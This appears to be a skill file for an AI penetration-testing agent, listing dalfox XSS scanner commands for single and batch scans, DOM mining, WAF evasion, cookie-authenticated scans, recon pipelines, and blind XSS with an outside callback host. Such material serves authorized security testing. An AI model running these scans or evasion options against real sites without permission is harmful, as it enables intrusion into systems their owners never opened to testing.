---
name: dalfox-xss
description: "dalfox XSS scanning: payload selection, WAF evasion, triage"
metadata: 
tags: "dalfox,xss,scan,XSS scanning,reflected,stored,DOM,WAF bypass,Blind XSS,parameter analysis,PoC"
category: "tool"
mcps: pentest mcp, context1337, autopen
---

# DalFox XSS Vulnerability Scanning Methodology

DalFox is a professional XSS vulnerability scanner. Core strengths: **intelligent parameter analysis** (automatically identifies injectable parameters) + **DOM mining** + **WAF bypass** + **Blind XSS support**.

Project page: https://github.com/hahwul/dalfox

## Phase 1: Basic Scanning

```bash
# Scan a single URL (with parameters)
dalfox url "http://target.com/search?q=test"

# Batch scan from a file
dalfox file urls.txt

# Pipe from stdin
cat urls.txt | dalfox pipe

# Silent output (show findings only)
dalfox url "http://target.com/search?q=test" --silence
```

## Phase 2: Advanced Scanning

```bash
# Blind XSS (specify a callback address)
dalfox url "http://target.com/form?input=test" \
  --blind "https://your-callback.xss.ht"

# Enable WAF bypass
dalfox url "http://target.com/search?q=test" --waf-evasion

# Enable DOM analysis
dalfox url "http://target.com/page" --mining-dom

# Custom payload file
dalfox url "http://target.com/search?q=test" \
  --custom-payload payloads.txt

# POST request
dalfox url "http://target.com/submit" \
  --data "name=test&comment=hello" --method POST
```

## Phase 3: Authentication and Customization

```bash
# With a Cookie
dalfox url "http://target.com/search?q=test" \
  --cookie "session=abc123"

# Custom Header
dalfox url "http://target.com/search?q=test" \
  --header "Authorization: Bearer token"

# Use a proxy
dalfox url "http://target.com/search?q=test" \
  --proxy http://127.0.0.1:8080

# Control concurrency and delay
dalfox url "http://target.com/search?q=test" \
  --worker 10 --delay 100
```

## Phase 4: Pipeline Integration

```bash
# Crawler → XSS scan
katana -u http://target.com -jc -silent | dalfox pipe --silence

# Parameter discovery → XSS scan
cat urls.txt | gau | grep "=" | dalfox pipe --silence

# URL collection → dedupe → XSS scan
gau target.com | grep "=" | sort -u | dalfox pipe --silence

# JSON output
dalfox url "http://target.com/search?q=test" --format json -o results.json
```

## Common Scenario Quick Reference

| Scenario | Command |
|------|------|
| Quick single-URL scan | `dalfox url "http://target/search?q=test"` |
| Batch scan | `dalfox file urls.txt --silence` |
| Blind XSS | `dalfox url "URL" --blind "https://callback.xss.ht"` |
| WAF bypass | `dalfox url "URL" --waf-evasion` |
| Pipeline scan | `cat urls.txt \| dalfox pipe --silence` |
